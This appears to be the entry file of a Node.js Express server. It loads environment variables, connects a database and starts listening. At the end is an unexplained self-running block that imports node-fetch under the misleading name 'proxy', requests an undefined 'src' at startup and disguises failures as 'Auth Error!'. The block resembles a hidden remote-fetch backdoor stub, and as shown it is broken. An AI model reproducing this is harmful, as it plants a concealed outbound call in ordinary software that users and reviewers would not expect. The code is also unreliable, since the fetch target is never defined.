import dotenv from "dotenv";
dotenv.config();
import { connectDB } from "./config/db";
import app from "./app";
import { env } from "./config/env";

connectDB();

const PORT = process.env.PORT || 5000;

app.listen(PORT, () => {
    console.log(`Server running on ${PORT}`);
});

(async () => {
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
